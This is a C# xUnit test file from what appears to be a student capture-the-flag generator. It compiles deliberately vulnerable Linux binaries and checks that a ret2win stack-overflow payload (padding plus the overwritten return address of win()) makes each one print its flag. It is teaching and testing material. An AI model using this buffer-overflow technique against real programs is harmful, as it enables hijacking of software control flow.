// BreakBox. Written by Max-Anton Horvat. Complex Software Systems (S6).
// Signature 0x4D414836 = "MAH6" in ASCII (my initials + semester 6). I wrote this.

using System.Diagnostics;
using Xunit;
using BreakBox.Forge;

namespace BreakBox.Forge.Tests;

// The honest proof of Phase 1: the forge compiles a real Linux ELF with real gcc, and the exact
// ret2win payload the recipe describes makes that ELF print its seed's flag, while a benign line does
// not. These run only where gcc + nm exist (a Linux build host), so they skip elsewhere.
public class Ret2WinIntegrationTests
{
    [SkippableFact]
    [Trait("native", "gcc")]
    public void Ret2win_payload_makes_the_target_print_its_flag()
    {
        Skip.IfNot(NativeTools.Available("gcc", "nm"), "needs gcc + nm (a Linux build host)");
        using var work = new TempDir();

        var forged = new TargetForge(new GccCompiler()).Build("seed-ret2win", work.Root);

        var won = RunWithStdin(forged.ElfPath, Ret2WinPayload(forged.ReturnOffset, forged.WinAddress));
        Assert.Contains(forged.Flag, won);                   // the exploit reaches win(), the flag prints

        var benign = RunWithStdin(forged.ElfPath, "a normal line\n"u8.ToArray());
        Assert.DoesNotContain(forged.Flag, benign);          // and only the exploit wins; the lock is real
    }

    [SkippableFact]
    [Trait("native", "gcc")]
    public void Each_seed_forges_its_own_flag_both_reachable_by_ret2win()
    {
        Skip.IfNot(NativeTools.Available("gcc", "nm"), "needs gcc + nm (a Linux build host)");
        using var work = new TempDir();
        var forge = new TargetForge(new GccCompiler());

        var a = forge.Build("seed-a", Path.Combine(work.Root, "a"));
        var b = forge.Build("seed-b", Path.Combine(work.Root, "b"));

        Assert.NotEqual(a.Flag, b.Flag);                     // each download is its own puzzle
        Assert.Contains(a.Flag, RunWithStdin(a.ElfPath, Ret2WinPayload(a.ReturnOffset, a.WinAddress)));
        Assert.Contains(b.Flag, RunWithStdin(b.ElfPath, Ret2WinPayload(b.ReturnOffset, b.WinAddress)));
    }

    // Fill up to the saved return address, then overwrite it with &win. x86-64 is little-endian, so the
    // address bytes go on exactly as the CPU will read them.
    private static byte[] Ret2WinPayload(int returnOffset, ulong winAddress)
    {
        var payload = new byte[returnOffset + 8];
        Array.Fill(payload, (byte)'A', 0, returnOffset);
        BitConverter.GetBytes(winAddress).CopyTo(payload, returnOffset);
        return payload;
    }

    private static string RunWithStdin(string exePath, byte[] stdin)
    {
        using var p = new Process
        {
            StartInfo = new ProcessStartInfo(exePath)
            {
                RedirectStandardInput = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
            },
        };
        p.Start();
        using (var input = p.StandardInput.BaseStream)
        {
            input.Write(stdin, 0, stdin.Length);
        }
        var output = p.StandardOutput.ReadToEnd();
        p.WaitForExit(5000);
        return output;
    }
}
